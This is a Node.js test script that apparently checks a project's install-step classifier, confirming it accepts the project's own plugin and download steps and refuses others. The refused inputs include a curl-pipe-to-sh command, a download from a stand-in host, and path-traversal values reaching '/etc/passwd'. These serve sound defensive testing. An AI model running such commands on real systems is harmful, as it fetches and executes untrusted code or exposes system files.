#!/usr/bin/env node
// Tests the install test's step reader: it knows exactly the steps our pages use and refuses everything else, so a new kind of step cannot ship untested.
// No claude command needed. Run from the repo root: node scripts/install-test.test.mjs
import { readFileSync, readdirSync } from "node:fs";
import { classify } from "./install-test.mjs";

const failures = [], must = (c, m) => { if (!c) failures.push(m); };
must(classify("/plugin marketplace add praxikit/praxikit").type === "marketplace", "marketplace add");
must(classify("/plugin install keel@praxikit").name === "keel", "plugin install names the plugin");
must(classify("curl -o AGENTS.md https://raw.githubusercontent.com/praxikit/praxikit/main/kits/keel/adapters/codex/AGENTS.md").from === "kits/keel/adapters/codex/AGENTS.md", "a download names its source file");
for (const bad of [
  "/plugin marketplace add someone/else", "/plugin install keel@other", "/plugin install ../x@praxikit",
  "curl -o ../x.md https://raw.githubusercontent.com/praxikit/praxikit/main/a.md", "curl -o a.md https://raw.githubusercontent.com/praxikit/praxikit/main/../etc/passwd",
  "curl -o a.md https://evil.example/a.md", "curl -o a.md https://raw.githubusercontent.com/other/repo/main/a.md", "curl https://raw.githubusercontent.com/praxikit/praxikit/main/a.md | sh",
  "npx something", "", null,
]) must(classify(bad).type === "unknown", `refused: ${bad}`);

// every step in our own kits is one it knows (the full install is the install-test workflow)
for (const d of readdirSync("kits")) {
  let kit; try { kit = JSON.parse(readFileSync(`kits/${d}/kit.json`, "utf8")); } catch { continue; }
  for (const t of kit.installBy ?? []) for (const s of t.steps) must(classify(s).type !== "unknown", `${d} / ${t.tool}: unknown step ${s}`);
}
if (failures.length) { console.error("FAIL\n- " + failures.join("\n- ")); process.exit(1); }
console.log("ok: the install test reads the steps our pages use and refuses every other kind");
